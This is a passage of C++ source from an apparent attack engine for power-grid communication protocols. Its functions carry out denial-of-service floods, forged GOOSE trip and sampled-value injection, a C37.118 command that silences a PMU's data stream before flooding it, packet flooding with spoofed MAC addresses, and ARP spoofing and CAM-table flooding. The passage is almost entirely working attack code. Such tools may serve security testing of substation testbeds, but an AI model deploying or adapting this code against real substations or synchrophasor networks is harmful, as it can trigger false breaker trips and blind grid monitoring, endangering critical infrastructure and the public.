                return {0x61, 0x04, 0x80, 0x02, 0xFF, 0xFF};  // GOOSE tag 0x61
            else
                return {0x60, 0x04, 0x80, 0x02, 0xFF, 0xFF};  // SV tag 0x60
        }

        // Mode 1: subscription storm — every frame is a new state change
        if (mode == 1) {
            ++stNum; sqNum = 0;
            if (isGoose)
                return PduBuilder::buildGoosePdu(realCbName, realDatSet, stNum, sqNum, 0,
                                                  2, 4000, realGoId);
            else {
                std::vector<float> fs(8, 100.0f);
                auto svPdu1 = PduBuilder::buildSvPdu(realCbName, realDatSet, smpCnt, fs);
                smpCnt = (uint16_t)((smpCnt + 1) % SMP_WRAP);
                return svPdu1;
            }
        }

        // Modes 2 & 3: channel/field targeting with real CB identity
        if (isGoose) {
            ++sqNum; if (sqNum == 0) ++stNum;
            int field    = m_params.gooseManipField;
            bool forceOn = (mode == 3);

            if (field == 2) {
                return PduBuilder::buildGoosePdu(
                    realCbName, realDatSet, stNum, sqNum, forceOn ? 1 : 0,
                    2, 4000, realGoId);
            }
            // Targeted: all-FALSE baseline, flip only selected field if forceOn
            auto pdu = PduBuilder::buildGoosePdu(realCbName, realDatSet, stNum, sqNum, 0,
                                                  2, 4000, realGoId);
            if (forceOn) {
                int targetIdx = (field == 0) ? 0
                              : (field == 1) ? 1
                              : m_params.flipBitIndex;
                pdu = mutateGooseApdu(pdu.data(), pdu.size(),
                    true, targetIdx, false, 0, 0xFF, false, 0, false, 0);
            }
            return pdu;
        } else {
            // SV: nominal baseline — only targeted channel(s) get modified value
            std::vector<float> fs(8, 100.0f);
            float targetVal = (mode == 2) ? 0.0f : 99999.0f;
            if (chan < 0)       { for (auto &v : fs) v = targetVal; }
            else if (chan < 8)  { fs[chan] = targetVal; }
            auto svPdu2 = PduBuilder::buildSvPdu(realCbName, realDatSet, smpCnt, fs);
            smpCnt = (uint16_t)((smpCnt + 1) % SMP_WRAP);
            return svPdu2;
        }
    };

    // ── L2 path ───────────────────────────────────────────────────────────
    if (isL2) {
#ifdef HAS_NPCAP
        L2Sender tx;
        if (!tx.open(m_ifaceName, m_ifaceDesc)) {
            emit errorOccurred(QString("DoS L2: cannot open adapter '%1' — run as Administrator.")
                                   .arg(QString::fromStdString(m_ifaceName)));
            return;
        }
        uint8_t srcMac[6];
        uint16_t et = isGoose ? 0x88B8 : 0x88BA;

        while (m_running) {
            randMac(srcMac);
            auto pdu = makePayload();
            if (needsAuthTrailer) pdu.insert(pdu.end(), 32, 0x00);
            auto frame = PduBuilder::buildL2Frame(realDstMac, srcMac, et, useAppId, pdu,
                                                   realVlanPri, realVlanID);
            for (int b = 0; b < burstSize && m_running; ++b) {
                tx.send(frame.data(), frame.size());
                ++m_injected;
            }
            if ((frameCount += burstSize) % 200 == 0)
                emit frameCaptured(QByteArray((const char*)frame.data(), (int)frame.size()),
                                   "L2-DoS", useAppId, (int)stNum, (int)sqNum, "INJ");
            if (sleepUs > 10)
                std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
        }
#else
        emit errorOccurred("DoS L2 requires Npcap (HAS_NPCAP not defined).");
#endif
        return;
    }

    // ── C37.118.2 UDP/TCP path ────────────────────────────────────────────
    if (isC37Proto(m_cfg.type)) {
        const bool v3 = (m_cfg.type == "C37118_2024" || m_cfg.type == "C37118_2024_TCP");
        uint16_t c37Id = m_params.targetAppId ? m_params.targetAppId
                       : (m_cfg.cbs.empty() ? (uint16_t)0x0001 : m_cfg.cbs[0].appID);
        uint16_t udpPort = m_cfg.udpPort ? m_cfg.udpPort : 4712;

        auto makeC37Payload = [&]() -> std::vector<uint8_t> {
            auto now_s = (uint32_t)(std::chrono::duration_cast<std::chrono::seconds>(
                std::chrono::system_clock::now().time_since_epoch()).count());
            switch (mode) {
                case 0: // Malformed: wrong FRAMESIZE, truncated
                    return {0xAA, (uint8_t)(v3?0x83:0x01), 0x00, 0x06,
                            (uint8_t)(c37Id>>8), (uint8_t)c37Id};
                case 1: // Subscription storm: rapid IDCODE cycling
                    ++frameCount;
                    return buildC37DataFrame((uint16_t)(frameCount & 0xFFFF), now_s,
                                             frameCount << 8, 0, 0, v3);
                case 2: // Channel knockout: FREQ=0, DFREQ=0
                    return buildC37DataFrame(c37Id, now_s, 0, 0, 0, v3);
                case 3: // Channel overload: FREQ/DFREQ at max deviation
                    return buildC37DataFrame(c37Id, now_s, 0, 32767, 32767, v3);
                default:
                    return buildC37DataFrame(c37Id, now_s, 0, 0, 0, v3);
            }
        };

        if (isC37TCP(m_cfg.type)) {
            // DoS targets the PMU — connect as PDC client (not listen as server)
            std::string pmuIP = "127.0.0.1";
            for (auto &cb : m_cfg.cbs) if (!cb.multicastIP.empty()) { pmuIP = cb.multicastIP; break; }
            if (!m_tcpRx.connect(pmuIP, udpPort)) {
                emit errorOccurred(QString("C37 TCP DoS: cannot connect to PMU at %1:%2 — "
                    "check PMU/PDC IP field and ensure PMU is running.")
                    .arg(QString::fromStdString(pmuIP)).arg(udpPort));
                return;
            }
            emit logMessage("INFO", QString("C37 TCP DoS: connected to PMU %1:%2 — sending CMD=0x0002 (stop data), then flooding.")
                .arg(QString::fromStdString(pmuIP)).arg(udpPort));
            // Send CMD=0x0002 (turn off data) to silence the real PMU stream
            auto stopCmd = buildC37CmdFrame(c37Id, 0x0002, v3);
            m_tcpRx.send(stopCmd.data(), stopCmd.size());

            while (m_running) {
                auto frame = makeC37Payload();
                for (int b = 0; b < burstSize && m_running; ++b) {
                    if (m_tcpRx.send(frame.data(), frame.size())) ++m_injected;
                    else { emit logMessage("WARN", "C37 TCP DoS: PMU closed connection."); goto c37tcp_dos_done; }
                }
                if (m_injected % 200 == 0)
                    emit frameCaptured(QByteArray((const char*)frame.data(),(int)frame.size()),
                                       v3?"C37-V3-DoS":"C37-V2-DoS", c37Id, (int)stNum, 0, "INJ");
                if (sleepUs > 10)
                    std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
            }
            c37tcp_dos_done:;
        } else {
            UdpSender c37Tx;
            std::string targetIP = "127.0.0.1";
            for (auto &cb : m_cfg.cbs) if (!cb.multicastIP.empty()) { targetIP = cb.multicastIP; break; }
            if (!c37Tx.open(m_ifaceIP)) {
                emit errorOccurred("DoS C37: cannot open UDP sender."); return;
            }
            while (m_running) {
                auto frame = makeC37Payload();
                for (int b = 0; b < burstSize && m_running; ++b) {
                    c37Tx.send(targetIP, udpPort, frame.data(), frame.size());
                    ++m_injected;
                }
                if (m_injected % 200 == 0)
                    emit frameCaptured(QByteArray((const char*)frame.data(),(int)frame.size()),
                                       v3?"C37-V3-DoS":"C37-V2-DoS", c37Id, (int)stNum, 0, "INJ");
                if (sleepUs > 10)
                    std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
            }
        }
        return;
    }

    // ── L3 UDP path (R-GOOSE / R-SV) ─────────────────────────────────────
    UdpSender tx;
    if (!tx.open(m_ifaceIP)) {
        emit errorOccurred(QString("DoS L3: cannot open UDP sender on IP '%1'.")
                               .arg(QString::fromStdString(m_ifaceIP)));
        return;
    }
    uint8_t sessionId    = isGoose ? 0xA1 : 0xA2;
    uint8_t payloadType  = isGoose ? 0x81 : 0x82;
    uint16_t l3Port      = (m_cfg.udpPort != 0) ? m_cfg.udpPort : 102;

    std::vector<std::string> targets;
    for (auto &cb : m_cfg.cbs)
        if (!cb.multicastIP.empty()) targets.push_back(cb.multicastIP);
    if (targets.empty()) {
        emit errorOccurred("DoS L3: no multicast IP in protocol config.");
        return;
    }
    size_t   tIdx    = 0;
    uint32_t spduNum = 1;

    while (m_running) {
        auto apdu = makePayload();
        auto spdu = PduBuilder::buildSpdu(sessionId, payloadType, useAppId, apdu, spduNum++);
        const std::string &dst = targets[tIdx % targets.size()];
        for (int b = 0; b < burstSize && m_running; ++b) {
            tx.send(dst, l3Port, spdu.data(), spdu.size());
            ++m_injected;
        }
        ++tIdx;
        if ((frameCount += burstSize) % 200 == 0)
            emit frameCaptured(QByteArray((const char*)spdu.data(), (int)spdu.size()),
                               "L3-DoS", useAppId, (int)stNum, (int)sqNum, "INJ");
        if (sleepUs > 10)
            std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
    }
}

// 04 – False Injection: craft fake trip frames (L2 GOOSE + L3 R-GOOSE)
void AttackEngine::runFalseInjector() {
    if (isSttpProto(m_cfg.type)) { runSttpFalseInjector(); return; }
    if (m_cfg.cbs.empty()) {
        emit errorOccurred("False Injection: no protocol CBs configured.");
        return;
    }

    const bool isL2 = (m_cfg.layer == "L2");
    uint16_t fakeAppId = m_params.targetAppId
        ? m_params.targetAppId
        : m_cfg.cbs[0].appID;

    int effectiveRate = std::max(1, m_params.floodRatePps * m_params.intensityPct / 100);
    int sleepUs = (effectiveRate > 0) ? (1000000 / effectiveRate) : 100000;
    uint32_t stNum = (fastRand() % 60000) + 1000;
    uint32_t sqNum = 0;

    std::string gocbRef = m_params.injectGocbRef.isEmpty()
        ? m_cfg.cbs[0].name : m_params.injectGocbRef.toStdString();
    std::string datSet = m_cfg.cbs[0].datSet;

    int lastVal = 0;

    // ── Helper: build GOOSE allData value ────────────────────────────────
    auto nextAllDataVal = [&]() -> int {
        int v;
        switch (m_params.injectValue) {
            case 0:  v = 0; break;
            case 1:  v = 1; break;
            case 2:  v = lastVal ^ 1; break;
            default: v = 1; break;
        }
        lastVal = v;
        return v;
    };

    // ── C37.118.2 UDP/TCP path ────────────────────────────────────────────
    if (isC37Proto(m_cfg.type)) {
        const bool v3 = (m_cfg.type == "C37118_2024" || m_cfg.type == "C37118_2024_TCP");
        uint16_t c37Id = fakeAppId ? fakeAppId : 0x0001;
        uint16_t udpPort = m_cfg.udpPort ? m_cfg.udpPort : 4712;

        // injectValue: 0=nominal(FREQ=0), 1=disturbed(FREQ=max), 2=alternating
        int lastC37Val = 0;
        auto nextC37Frame = [&]() -> std::vector<uint8_t> {
            auto soc = (uint32_t)(std::chrono::duration_cast<std::chrono::seconds>(
                std::chrono::system_clock::now().time_since_epoch()).count());
            int16_t freq = 0, dfreq = 0;
            switch (m_params.injectValue) {
                case 0: freq = 0;     dfreq = 0;     break;  // nominal
                case 1: freq = 32767; dfreq = 32767; break;  // max deviation (trip condition)
                case 2: lastC37Val ^= 1;                      // alternate nominal/disturbed
                        freq = lastC37Val ? 32767 : 0;
                        dfreq = freq;
                        break;
                default: freq = 0; dfreq = 0; break;
            }
            if (m_params.injectBurst) ++stNum;  // rapid stNum equiv: advance SOC on burst
            return buildC37DataFrame(c37Id, soc, (uint32_t)sqNum++ << 8, freq, dfreq, v3);
        };

        if (isC37TCP(m_cfg.type)) {
            m_tcpTx.listen(udpPort, m_ifaceIP);
            while (m_running) {
                auto frame = nextC37Frame();
                if (m_params.injectBurst) {
                    m_tcpTx.send(frame.data(), frame.size()); ++m_injected;
                    std::this_thread::sleep_for(std::chrono::microseconds(2000));
                    auto frame2 = nextC37Frame();
                    m_tcpTx.send(frame2.data(), frame2.size()); ++m_injected;
                    emit frameCaptured(QByteArray((const char*)frame2.data(),(int)frame2.size()),
                                       v3?"C37-V3":"C37-V2", c37Id, (int)stNum, (int)sqNum, "INJ");
                } else {
                    m_tcpTx.send(frame.data(), frame.size()); ++m_injected;
                    emit frameCaptured(QByteArray((const char*)frame.data(),(int)frame.size()),
                                       v3?"C37-V3":"C37-V2", c37Id, (int)stNum, (int)sqNum, "INJ");
                }
                if (sleepUs > 100)
                    std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
            }
        } else {
            UdpSender c37Tx;
            std::string targetIP = "127.0.0.1";
            for (auto &cb : m_cfg.cbs) if (!cb.multicastIP.empty()) { targetIP = cb.multicastIP; break; }
            if (!c37Tx.open(m_ifaceIP)) {
                emit errorOccurred("False Injection C37: cannot open UDP sender."); return;
            }
            while (m_running) {
                auto frame = nextC37Frame();
                if (m_params.injectBurst) {
                    c37Tx.send(targetIP, udpPort, frame.data(), frame.size()); ++m_injected;
                    std::this_thread::sleep_for(std::chrono::microseconds(2000));
                    auto frame2 = nextC37Frame();
                    c37Tx.send(targetIP, udpPort, frame2.data(), frame2.size()); ++m_injected;
                    emit frameCaptured(QByteArray((const char*)frame2.data(),(int)frame2.size()),
                                       v3?"C37-V3":"C37-V2", c37Id, (int)stNum, (int)sqNum, "INJ");
                } else {
                    c37Tx.send(targetIP, udpPort, frame.data(), frame.size()); ++m_injected;
                    emit frameCaptured(QByteArray((const char*)frame.data(),(int)frame.size()),
                                       v3?"C37-V3":"C37-V2", c37Id, (int)stNum, (int)sqNum, "INJ");
                }
                if (sleepUs > 100)
                    std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
            }
        }
        return;
    }

    // ── L2 path ───────────────────────────────────────────────────────────
    if (isL2) {
#ifdef HAS_NPCAP
        L2Sender tx;
        if (!tx.open(m_ifaceName, m_ifaceDesc)) {
            emit errorOccurred("False Injection: failed to open L2 sender.");
            return;
        }
        const bool isSvFI = (m_cfg.type == "SV");
        const bool needsAuthTrailerFI = (m_cfg.type == "GOOSE_HMAC" || m_cfg.type == "GOOSE_PQ");
        uint8_t dstMac[6], srcMac[6];
        derive_multicast_mac(dstMac, fakeAppId, !isSvFI);
        uint16_t svSmpCnt = m_lastSmpCntValid.load() ? m_lastSmpCnt.load() : 0;
        const uint16_t SV_WRAP = 4000;
        int lastSvVal = 0;

        while (m_running) {
            if (m_params.useSpoofMac) std::memcpy(srcMac, m_params.spoofMac, 6);
            else randMac(srcMac);

            if (isSvFI) {
                // ── L2 SV false injection ────────────────────────────────
                float injVal = (m_params.injectValue == 0) ? 100.0f
                             : (m_params.injectValue == 1) ? 99999.0f
                             : ((lastSvVal ^= 1) ? 99999.0f : 100.0f);
                std::vector<float> fs(8, injVal);
                auto pdu = PduBuilder::buildSvPdu(gocbRef, datSet, svSmpCnt, fs);
                svSmpCnt = (uint16_t)((svSmpCnt + 1) % SV_WRAP);
                auto frame = PduBuilder::buildL2Frame(dstMac, srcMac, 0x88BA, fakeAppId, pdu,
                                                       m_cfg.cbs[0].vlanPri, m_cfg.cbs[0].vlanID);
                tx.send(frame.data(), frame.size()); ++m_injected;
                if (m_injected % 200 == 0)
                    emit frameCaptured(QByteArray((const char*)frame.data(), (int)frame.size()),
                                       "SV", fakeAppId, (int)svSmpCnt, 0, "INJ");
            } else {
                // ── L2 GOOSE false injection ─────────────────────────────
                int allDataVal = nextAllDataVal();
                auto pdu = PduBuilder::buildGoosePdu(gocbRef, datSet, stNum, sqNum, allDataVal);
                if (needsAuthTrailerFI) pdu.insert(pdu.end(), 32, 0x00);

                // Helper: build GOOSE L2 frame with optional HMAC/PQ auth trailer
                auto makeGooseFrame = [&](uint32_t stN, uint32_t sqN, int val) -> std::vector<uint8_t> {
                    auto gp = PduBuilder::buildGoosePdu(gocbRef, datSet, stN, sqN, val);
                    if (needsAuthTrailerFI) gp.insert(gp.end(), 32, 0x00);
                    return PduBuilder::buildL2Frame(dstMac, srcMac, 0x88B8, fakeAppId, gp,
                                                     m_cfg.cbs[0].vlanPri, m_cfg.cbs[0].vlanID);
                };

                if (m_params.injectBurst) {
                    const int T1_MS = m_cfg.cbs[0].minTimeMs;
                    const int T2_MS = m_cfg.cbs[0].maxTimeMs;
                    for (int sq = 0; sq <= 3 && m_running; ++sq) {
                        auto frame = makeGooseFrame(stNum, sq, allDataVal);
                        tx.send(frame.data(), frame.size()); ++m_injected;
                        if (sq < 3)
                            std::this_thread::sleep_for(std::chrono::milliseconds(T1_MS));
                    }
                    emit frameCaptured(QByteArray(), "GOOSE", fakeAppId, (int)stNum, 3, "INJ");
                    int t2 = T1_MS;
                    for (int sq = 4; sq <= 8 && m_running; ++sq) {
                        std::this_thread::sleep_for(std::chrono::milliseconds(t2));
                        auto frame = makeGooseFrame(stNum, sq, allDataVal);
                        tx.send(frame.data(), frame.size()); ++m_injected;
                        t2 = std::min(t2 * 2, T2_MS);
                    }
                    sqNum = 0;
                } else {
                    auto frame = PduBuilder::buildL2Frame(dstMac, srcMac, 0x88B8, fakeAppId, pdu,
                                                           m_cfg.cbs[0].vlanPri, m_cfg.cbs[0].vlanID);
                    tx.send(frame.data(), frame.size()); ++m_injected;
                    emit frameCaptured(QByteArray((const char*)frame.data(), (int)frame.size()),
                                       "GOOSE", fakeAppId, (int)stNum, (int)sqNum, "INJ");
                    ++sqNum;
                }
                ++stNum;
            }
            if (sleepUs > 100)
                std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
        }
#else
        emit errorOccurred("False Injection L2 requires Npcap.");
#endif
        return;
    }

    // ── L3 R-GOOSE / R-SV path (UDP SPDU) ────────────────────────────────
    const bool isRSvFI = (m_cfg.type == "R_SV");
    const uint8_t l3SessionId   = isRSvFI ? 0xA2 : 0xA1;
    const uint8_t l3PayloadType = isRSvFI ? 0x82 : 0x81;
    UdpSender tx;
    if (!tx.open(m_ifaceIP)) {
        emit errorOccurred(QString("False Injection L3: cannot open UDP sender on IP '%1'.")
                               .arg(QString::fromStdString(m_ifaceIP)));
        return;
    }
    std::vector<std::string> targets;
    for (auto &cb : m_cfg.cbs)
        if (!cb.multicastIP.empty()) targets.push_back(cb.multicastIP);
    if (targets.empty()) {
        emit errorOccurred("False Injection L3: no multicast IP in protocol config.");
        return;
    }
    size_t   tIdx    = 0;
    uint32_t spduNum = 1;
    uint16_t l3Port  = (m_cfg.udpPort != 0) ? m_cfg.udpPort : (isRSvFI ? 4714 : 4713);
    uint16_t l3SmpCnt = 0;
    const uint16_t L3_SV_WRAP = 4000;
    int lastRSvVal = 0;

    while (m_running) {
        if (isRSvFI) {
            // ── R-SV false injection ─────────────────────────────────────
            float injVal = (m_params.injectValue == 0) ? 100.0f
                         : (m_params.injectValue == 1) ? 99999.0f
                         : ((lastRSvVal ^= 1) ? 99999.0f : 100.0f);
            std::vector<float> fs(8, injVal);
            auto apdu = PduBuilder::buildSvPdu(gocbRef, datSet, l3SmpCnt, fs);
            l3SmpCnt = (uint16_t)((l3SmpCnt + 1) % L3_SV_WRAP);
            auto spdu = PduBuilder::buildSpdu(l3SessionId, l3PayloadType, fakeAppId, apdu, spduNum++);
            tx.send(targets[tIdx % targets.size()], l3Port, spdu.data(), spdu.size()); ++m_injected;
            if (m_injected % 200 == 0)
                emit frameCaptured(QByteArray((const char*)spdu.data(), (int)spdu.size()),
                                   "R-SV", fakeAppId, (int)l3SmpCnt, 0, "INJ");
        } else {
            // ── R-GOOSE false injection ───────────────────────────────────
            int allDataVal = nextAllDataVal();
            const int T1_MS = m_cfg.cbs[0].minTimeMs;
            const int T2_MS = m_cfg.cbs[0].maxTimeMs;

            if (m_params.injectBurst) {
                for (int sq = 0; sq <= 3 && m_running; ++sq) {
                    auto apdu = PduBuilder::buildGoosePdu(gocbRef, datSet, stNum, sq, allDataVal);
                    auto spdu = PduBuilder::buildSpdu(l3SessionId, l3PayloadType, fakeAppId, apdu, spduNum++);
                    tx.send(targets[tIdx % targets.size()], l3Port, spdu.data(), spdu.size()); ++m_injected;
                    if (sq < 3)
                        std::this_thread::sleep_for(std::chrono::milliseconds(T1_MS));
                }
                emit frameCaptured(QByteArray(), "R-GOOSE", fakeAppId, (int)stNum, 3, "INJ");
                sqNum = 0;
                int t2 = T1_MS;
                for (int sq = 4; sq <= 8 && m_running; ++sq) {
                    std::this_thread::sleep_for(std::chrono::milliseconds(t2));
                    auto apdu = PduBuilder::buildGoosePdu(gocbRef, datSet, stNum, sq, allDataVal);
                    auto spdu = PduBuilder::buildSpdu(l3SessionId, l3PayloadType, fakeAppId, apdu, spduNum++);
                    tx.send(targets[tIdx % targets.size()], l3Port, spdu.data(), spdu.size()); ++m_injected;
                    t2 = std::min(t2 * 2, T2_MS);
                }
            } else {
                auto apdu = PduBuilder::buildGoosePdu(gocbRef, datSet, stNum, sqNum, allDataVal);
                auto spdu = PduBuilder::buildSpdu(l3SessionId, l3PayloadType, fakeAppId, apdu, spduNum++);
                const std::string &dst = targets[tIdx % targets.size()];
                tx.send(dst, l3Port, spdu.data(), spdu.size()); ++m_injected;
                emit frameCaptured(QByteArray((const char*)spdu.data(), (int)spdu.size()),
                                   "R-GOOSE", fakeAppId, (int)stNum, (int)sqNum, "INJ");
                ++sqNum;
            }
            ++stNum;
        }
        ++tIdx;
        if (!m_params.injectBurst && sleepUs > 100)
            std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
    }
}

// 07 – Packet Flooding: valid-looking frames at max rate (L2 + L3 + C37.118.2)
void AttackEngine::runPacketFlood() {
    if (isSttpProto(m_cfg.type)) { runSttpDoS(); return; }
    if (m_cfg.cbs.empty()) {
        emit errorOccurred("Packet Flooding: no protocol CBs configured.");
        return;
    }

    const bool isGoose = (m_cfg.type == "GOOSE");
    const bool isL2    = (m_cfg.layer == "L2");
    uint16_t useAppId  = m_params.targetAppId ? m_params.targetAppId : m_cfg.cbs[0].appID;
    int effectiveRate  = std::max(1, m_params.floodRatePps * m_params.intensityPct / 100);
    int sleepUs        = (effectiveRate > 0) ? (1000000 / effectiveRate) : 100;
    uint32_t seq       = 0;

    // ── C37.118.2 path ────────────────────────────────────────────────────
    if (isC37Proto(m_cfg.type)) {
        const bool v3 = (m_cfg.type == "C37118_2024" || m_cfg.type == "C37118_2024_TCP");
        uint16_t c37Id = useAppId ? useAppId : 0x0001;
        uint16_t udpPort = m_cfg.udpPort ? m_cfg.udpPort : 4712;

        if (isC37TCP(m_cfg.type)) {
            m_tcpTx.listen(udpPort, m_ifaceIP);
            while (m_running) {
                auto soc = (uint32_t)(std::chrono::duration_cast<std::chrono::seconds>(
                    std::chrono::system_clock::now().time_since_epoch()).count());
                // Vary FREQ each frame to simulate real phasor stream
                int16_t freq  = (int16_t)((int)(fastRand() % 201) - 100);  // ±100 mHz noise
                int16_t dfreq = (int16_t)((int)(fastRand() % 21)  -  10);
                auto frame = buildC37DataFrame(c37Id, soc, seq++ << 8, freq, dfreq, v3);
                m_tcpTx.send(frame.data(), frame.size()); ++m_injected;
                if (seq % 50 == 0)
                    emit frameCaptured(QByteArray((const char*)frame.data(),(int)frame.size()),
                                       v3?"C37-V3":"C37-V2", c37Id, (int)seq, 0, "INJ");
                if (sleepUs > 100)
                    std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
            }
        } else {
            UdpSender c37Tx;
            std::string targetIP = "127.0.0.1";
            for (auto &cb : m_cfg.cbs) if (!cb.multicastIP.empty()) { targetIP = cb.multicastIP; break; }
            if (!c37Tx.open(m_ifaceIP)) {
                emit errorOccurred("Packet Flooding C37: cannot open UDP sender."); return;
            }
            while (m_running) {
                auto soc = (uint32_t)(std::chrono::duration_cast<std::chrono::seconds>(
                    std::chrono::system_clock::now().time_since_epoch()).count());
                int16_t freq  = (int16_t)((int)(fastRand() % 201) - 100);
                int16_t dfreq = (int16_t)((int)(fastRand() % 21)  -  10);
                auto frame = buildC37DataFrame(c37Id, soc, seq++ << 8, freq, dfreq, v3);
                c37Tx.send(targetIP, udpPort, frame.data(), frame.size()); ++m_injected;
                if (seq % 50 == 0)
                    emit frameCaptured(QByteArray((const char*)frame.data(),(int)frame.size()),
                                       v3?"C37-V3":"C37-V2", c37Id, (int)seq, 0, "INJ");
                if (sleepUs > 100)
                    std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
            }
        }
        return;
    }

    // SV smpCnt: continue from last captured value for continuity (Phase 3.2)
    uint16_t floodSmpCnt = m_lastSmpCntValid.load() ? m_lastSmpCnt.load() : 0;
    const uint16_t FLOOD_SMP_WRAP = 4000;

    auto makePdu = [&]() -> std::vector<uint8_t> {
        if (isGoose)
            return PduBuilder::buildGoosePdu(m_cfg.cbs[0].name, m_cfg.cbs[0].datSet,
                                              fastRand() % 65535, seq & 0xFFFF, (int)(seq & 1));
        std::vector<float> fs(8, 100.0f * (float)(fastRand() % 10 + 1));
        auto pdu = PduBuilder::buildSvPdu(m_cfg.cbs[0].name, m_cfg.cbs[0].datSet,
                                           floodSmpCnt, fs);
        floodSmpCnt = (uint16_t)((floodSmpCnt + 1) % FLOOD_SMP_WRAP);
        return pdu;
    };

    // ── L2 path ───────────────────────────────────────────────────────────
    if (isL2) {
#ifdef HAS_NPCAP
        L2Sender tx;
        if (!tx.open(m_ifaceName, m_ifaceDesc)) {
            emit errorOccurred("Packet Flooding: failed to open L2 sender.");
            return;
        }
        uint8_t dstMac[6], srcMac[6];
        derive_multicast_mac(dstMac, useAppId, isGoose);
        uint16_t et = isGoose ? 0x88B8 : 0x88BA;

        while (m_running) {
            randMac(srcMac);
            auto pdu   = makePdu();
            auto frame = PduBuilder::buildL2Frame(dstMac, srcMac, et, useAppId, pdu,
                                                   m_cfg.cbs[0].vlanPri, m_cfg.cbs[0].vlanID);
            tx.send(frame.data(), frame.size()); ++m_injected; ++seq;
            if (seq % 50 == 0)
                emit frameCaptured(QByteArray((const char*)frame.data(), (int)frame.size()),
                                   isGoose ? "GOOSE" : "SV",
                                   useAppId, (int)(seq & 0xFFFF), 0, "INJ");
            if (sleepUs > 100)
                std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
        }
#else
        emit errorOccurred("Packet Flooding L2 requires Npcap.");
#endif
        return;
    }

    // ── L3 path (R-GOOSE / R-SV) ──────────────────────────────────────────
    UdpSender tx;
    if (!tx.open(m_ifaceIP)) {
        emit errorOccurred(QString("Packet Flooding L3: cannot open UDP sender on IP '%1'.")
                               .arg(QString::fromStdString(m_ifaceIP)));
        return;
    }
    std::vector<std::string> targets;
    for (auto &cb : m_cfg.cbs)
        if (!cb.multicastIP.empty()) targets.push_back(cb.multicastIP);
    if (targets.empty()) {
        emit errorOccurred("Packet Flooding L3: no multicast IP in protocol config.");
        return;
    }
    uint8_t sessionId   = isGoose ? 0xA1 : 0xA2;
    uint8_t payloadType = isGoose ? 0x81 : 0x82;
    uint16_t l3Port     = (m_cfg.udpPort != 0) ? m_cfg.udpPort : (isGoose ? 4713 : 4714);
    size_t   tIdx    = 0;
    uint32_t spduNum = 1;

    while (m_running) {
        auto apdu = makePdu();
        auto spdu = PduBuilder::buildSpdu(sessionId, payloadType, useAppId, apdu, spduNum++);
        tx.send(targets[tIdx % targets.size()], l3Port, spdu.data(), spdu.size());
        ++m_injected; ++seq; ++tIdx;
        if (seq % 50 == 0)
            emit frameCaptured(QByteArray((const char*)spdu.data(), (int)spdu.size()),
                               isGoose ? "R-GOOSE" : "R-SV",
                               useAppId, (int)(seq & 0xFFFF), 0, "INJ");
        if (sleepUs > 100)
            std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
    }
}

// ── Get real adapter MAC via Windows IP Helper API ────────────────────────
static bool getAdapterMacByGuid(const std::string &ifaceDesc, uint8_t mac[6]) {
#ifdef _WIN32
    // ifaceDesc is GUID like "{DCFA269B-...}" — strip braces for AdapterName match
    std::string guid = ifaceDesc;
    if (!guid.empty() && guid[0] == '{') guid = guid.substr(1, guid.size() - 2);

    ULONG bufLen = 0;
    GetAdaptersInfo(nullptr, &bufLen);
    std::vector<uint8_t> buf(bufLen);
    PIP_ADAPTER_INFO p = reinterpret_cast<PIP_ADAPTER_INFO>(buf.data());
    if (GetAdaptersInfo(p, &bufLen) != NO_ERROR) return false;
    for (; p; p = p->Next) {
        if (guid == p->AdapterName) {
            std::memcpy(mac, p->Address, 6);
            return true;
        }
    }
#endif
    return false;
}

// 11 – MAC/ARP Flooding: overflow switch CAM table
void AttackEngine::runArpFlood() {
#ifdef HAS_NPCAP
    L2Sender tx;
    if (!tx.open(m_ifaceName, m_ifaceDesc)) {
        emit errorOccurred("ARP Flooding: failed to open L2 sender.");
        return;
    }
    uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
    uint8_t sndMac[6], tgtMac[6];
    uint32_t senderIp = 0xC0A80101u;  // 192.168.1.1 base
    uint32_t targetIp = 0xC0A8010Eu;  // 192.168.1.14

    // Get real adapter MAC — Wi-Fi rejects frames with spoofed src MACs;
    // using the real MAC lets ARP frames pass through the Wi-Fi driver.
    uint8_t realMac[6] = {0x02,0x00,0x00,0x00,0x00,0x01};
    getAdapterMacByGuid(m_ifaceDesc, realMac);

    // Parse spoof-as IP if provided
    uint32_t spoofIp = 0;
    if (!m_params.arpSpoofAsIp.isEmpty()) {
        QStringList parts = m_params.arpSpoofAsIp.split('.');
        if (parts.size() == 4) {
            spoofIp = ((uint32_t)parts[0].toUInt() << 24) |
                      ((uint32_t)parts[1].toUInt() << 16) |
                      ((uint32_t)parts[2].toUInt() <<  8) |
                       (uint32_t)parts[3].toUInt();
        }
    }

    int effectiveArpRate = std::max(1, m_params.arpRatePps * m_params.intensityPct / 100);
    int sleepUs = (effectiveArpRate > 0) ? (1000000 / effectiveArpRate) : 1000;

    while (m_running) {
        std::vector<uint8_t> frame;
        // Use real adapter MAC as source — randomise only last 3 bytes on wired,
        // keep exact real MAC on Wi-Fi (Wi-Fi driver rejects non-associated MACs).
        std::memcpy(sndMac, realMac, 6);
        // Vary last octet to create multiple ARP entries while keeping OUI valid
        sndMac[5] = (uint8_t)(senderIp & 0xFF);

        switch (m_params.arpFloodType) {
            case 0: // Gratuitous ARP — sender claims to own IP but broadcasts
                // Cycle last octet 1–254 (skip .0 network addr and .255 broadcast)
                senderIp = (senderIp & 0xFFFFFF00u) | (((senderIp & 0xFFu) % 254u) + 1u);
                frame = buildArpReply(sndMac, senderIp, bcast, senderIp); // target=self
                break;
            case 1: // ARP Spoof — claim to be the spoofIp (poison neighbour cache)
                std::memset(tgtMac, 0xFF, 6);
                frame = buildArpReply(sndMac, spoofIp ? spoofIp : senderIp,
                                      tgtMac, targetIp);
                break;
            case 2: // MAC Storm — unique src IPs to flood ARP cache
            default:
                senderIp = (senderIp & 0xFFFFFF00u) | (((senderIp & 0xFFu) % 254u) + 1u);
                frame = buildArpReply(sndMac, senderIp, bcast, targetIp);
